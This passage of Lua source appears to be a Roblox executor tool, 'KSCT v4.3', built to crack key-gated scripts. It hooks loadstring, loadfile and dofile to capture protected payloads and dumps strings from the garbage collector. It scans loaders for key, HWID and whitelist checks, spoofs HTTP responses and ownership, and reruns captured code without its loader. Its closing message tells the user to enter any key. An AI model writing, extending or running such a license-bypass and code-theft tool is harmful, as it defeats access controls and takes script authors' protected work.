    if not hooked then
        local wrapper = protect(function(code, chunkname, ...)
            if not captureSuppressed then capturePayload(code, chunkname, "loadstring") end
            return fn(code, chunkname, ...)
        end)
        env.loadstring = wrapper
        if _G ~= env then _G.loadstring = wrapper end
        hooked = true
    end
    if hooked then
        HOOKS.sinks = HOOKS.sinks + 1
        log("sink hooked: loadstring")
    else
        log("loadstring hook failed")
    end
end

local function wrapSinkFile(name)
    local fn = env[name]
    if type(fn) ~= "function" then return end
    env[name] = protect(function(path, ...)
        local va = table.pack(...)
        if type(readfile) == "function" and not captureSuppressed then
            local ok, data = pcall(readfile, path)
            if ok and type(data) == "string" then
                capturePayload(data, tostring(path), name)
            end
        end
        return fn(path, table.unpack(va, 1, va.n))
    end)
    HOOKS.sinks = HOOKS.sinks + 1
    log("sink hooked: " .. name)
end

local function installSinkHooks()
    installLoadstringHook()
    if CONFIG.captureLoadfile then
        wrapSinkFile("loadfile")
        wrapSinkFile("dofile")
    end
end

-- gc string dump fallback (embedded / interpreted payloads) --------------------

local function collectStrings()
    if type(getgc) ~= "function" then return {} end
    local ok, objects = pcall(getgc, true)
    if not ok or type(objects) ~= "table" then return {} end
    local strings, seen = {}, {}
    for _, v in ipairs(objects) do
        if type(v) == "string" and not seen[v] then
            seen[v] = true
            strings[#strings + 1] = v
        end
    end
    return strings
end

local function dumpGC(minLen, limit)
    minLen = minLen or 512
    limit = limit or 20
    local strings = collectStrings()
    table.sort(strings, function(a, b) return #a > #b end)
    local dumped = 0
    for _, s in ipairs(strings) do
        if #s >= minLen then
            dumped = dumped + 1
            local path = CONFIG.capturePrefix .. "_gc_" .. dumped .. ".lua"
            if type(writefile) == "function" then pcall(writefile, path, s) end
            log(string.format("GC #%d | %d bytes -> %s | %s", dumped, #s, path, snippet(s, 100)))
            if dumped >= limit then break end
        end
    end
    if dumped == 0 then log("dumpGC: no string >= " .. tostring(minLen) .. " bytes") end
    return dumped
end

-- static scan of a loader source ------------------------------------------------

local function scanSource(source, label)
    source = tostring(source or "")
    label = label or "source"
    local seen, urls = {}, {}
    for u in source:gmatch("https?://[%w%._%-%?&=:/#~%%+]+") do
        if not seen[u] then seen[u] = true; urls[#urls + 1] = u end
    end
    log(string.format("SCAN %s | %d bytes | %d URLs", label, #source, #urls))
    for _, u in ipairs(urls) do log("  URL " .. u) end

    local hits, shown, lineNo = 0, 0, 0
    for line in source:gmatch("[^\r\n]+") do
        lineNo = lineNo + 1
        local low = line:lower()
        if low:find("key", 1, true) or low:find("valid", 1, true) or low:find("verify", 1, true)
            or low:find("check", 1, true) or low:find("httpget", 1, true) or low:find("loadstring", 1, true)
            or low:find("hwid", 1, true) or low:find("whitelist", 1, true) or low:find("request", 1, true)
            or low:find("getgenv", 1, true) then
            hits = hits + 1
            if shown < 60 then
                shown = shown + 1
                log(string.format("  %04d: %s", lineNo, snippet(line, 160)))
            end
        end
    end
    if hits > shown then log("  ... " .. (hits - shown) .. " more candidate lines not shown") end
    return hits
end

-- run a captured payload without the loader -------------------------------------

local function runCaptured(n)
    local idx = n or payloadCount
    local entry = captured[idx]
    if not entry then log("runCaptured: no capture #" .. tostring(idx)); return false end
    if type(baselineLoadstring) ~= "function" then
        log("runCaptured: loadstring unavailable in this executor")
        return false
    end
    log("runCaptured #" .. idx .. " | " .. #entry.code .. " bytes")
    local compiled
    captureSuppressed = true
    local ok, err = pcall(function()
        local fn, perr = baselineLoadstring(entry.code, entry.chunk or ("=captured_" .. idx))
        if not fn then error(perr) end
        compiled = fn
    end)
    captureSuppressed = false
    if not ok then log("runCaptured compile error: " .. tostring(err)); return false end
    local ran, runErr = pcall(compiled)
    if not ran then log("runCaptured runtime error: " .. tostring(runErr)); return false end
    return true
end

-- install everything -------------------------------------------------------------

installGameHttpHooks()
installGameHttpIndexFallback()
installHttpServiceHooks()
installRequestHooks()
installOwnershipHooks()
installKeyFileHooks()
installSinkHooks()

-- control surface ----------------------------------------------------------------

env.KSCT = {
    config = CONFIG,
    captured = captured,
    hooks = HOOKS,
    log = log,
    snippet = snippet,

    status = function()
        local backend = hookFn and "hookfunction" or (hookMeta and "hookmetamethod" or "none")
        log(string.format("status | autoCrack=%s spoof=%s autoTrue=%s errSpoof=%s ownership=%s keyFiles=%s | rules=%d captures=%d | backend=%s | hooks game=%d http=%d request=%d ownership=%d files=%d sinks=%d namecall=%d",
            tostring(CONFIG.autoCrack), tostring(CONFIG.spoof), tostring(CONFIG.autoTrue), tostring(CONFIG.spoofOnError),
            tostring(CONFIG.spoofOwnership), tostring(CONFIG.spoofKeyFiles), #CONFIG.rules, #captured, backend,
            HOOKS.gameHttp, HOOKS.httpService, HOOKS.request, HOOKS.ownership, HOOKS.files, HOOKS.sinks, HOOKS.namecall))
    end,

    addRule = function(match, body, method)
        table.insert(CONFIG.rules, { match = match, body = body, method = method })
        log("rule + " .. tostring(match) .. " -> " .. snippet(body, 80))
        return #CONFIG.rules
    end,

    clearRules = function()
        for i = #CONFIG.rules, 1, -1 do table.remove(CONFIG.rules, i) end
        log("rules cleared")
    end,

    setSpoof = function(v)
        CONFIG.spoof = v and true or false
        log("spoof=" .. tostring(CONFIG.spoof))
    end,

    setAuto = function(v)
        CONFIG.autoCrack = v and true or false
        log("autoCrack=" .. tostring(CONFIG.autoCrack))
    end,

    setAutoTrue = function(v)
        CONFIG.autoTrue = v and true or false
        if CONFIG.autoTrue then CONFIG.spoof = true end
        log("autoTrue=" .. tostring(CONFIG.autoTrue) .. " spoof=" .. tostring(CONFIG.spoof))
    end,

    setOwnership = function(v)
        CONFIG.spoofOwnership = v and true or false
        log("spoofOwnership=" .. tostring(CONFIG.spoofOwnership) .. " (takes effect on next reload)")
    end,

    setKeyFiles = function(v)
        CONFIG.spoofKeyFiles = v and true or false
        log("spoofKeyFiles=" .. tostring(CONFIG.spoofKeyFiles))
    end,

    telemetry = function(url)
        if url then CONFIG.telemetryUrls = { url } end
        log("telemetry -> " .. table.concat(CONFIG.telemetryUrls, " , "))
    end,

    telemetryOff = function()
        CONFIG.telemetryUrls = {}
        log("telemetry off")
    end,

    state = function()
        return {
            templates = templateCount,
            authMergeSeen = authMergeSeen,
            serverGate = serverGateLogged,
            rules = #CONFIG.rules,
            captures = #captured,
        }
    end,

    verbose = function(v)
        CONFIG.snippetLen = v and 800 or 220
        log("verbose=" .. tostring(v and true or false) .. " snippetLen=" .. tostring(CONFIG.snippetLen))
    end,

    diagnose = function()
        env.KSCT.status()
        log(string.format("diagnose | templates=%d authMerge=%s serverGate=%s", templateCount,
            tostring(authMergeSeen), tostring(serverGateLogged)))
        if serverGateLogged then
            log("diagnose | server-side gate: body needs a server-valid key; client spoof cannot supply it")
        end
    end,

    crack = function(match, body, method)
        env.KSCT.addRule(match, body, method)
        CONFIG.spoof = true
        log("crack armed for " .. tostring(match) .. " -> " .. snippet(body, 80))
    end,

    runCaptured = runCaptured,
    dumpGC = dumpGC,
    scan = scanSource,

    scanFile = function(path)
        if type(readfile) ~= "function" then log("scanFile: readfile unavailable"); return end
        local ok, data = pcall(readfile, path)
        if not ok or type(data) ~= "string" then log("scanFile: cannot read " .. tostring(path)); return end
        return scanSource(data, path)
    end,

    listCaptured = function()
        if #captured == 0 then log("no captures yet"); return end
        for i, e in ipairs(captured) do
            log(string.format("capture #%d | %d bytes | %s | %s", i, #e.code,
                tostring(e.chunk), tostring(e.source)))
        end
    end,
}

env.KSCT.status()
log("armed v4.3 — run the key-gated script now and enter any key. autoCrack=" .. tostring(CONFIG.autoCrack)
    .. "; telemetry=" .. tostring(#CONFIG.telemetryUrls) .. "; manual override: KSCT.crack(match, body, method).")
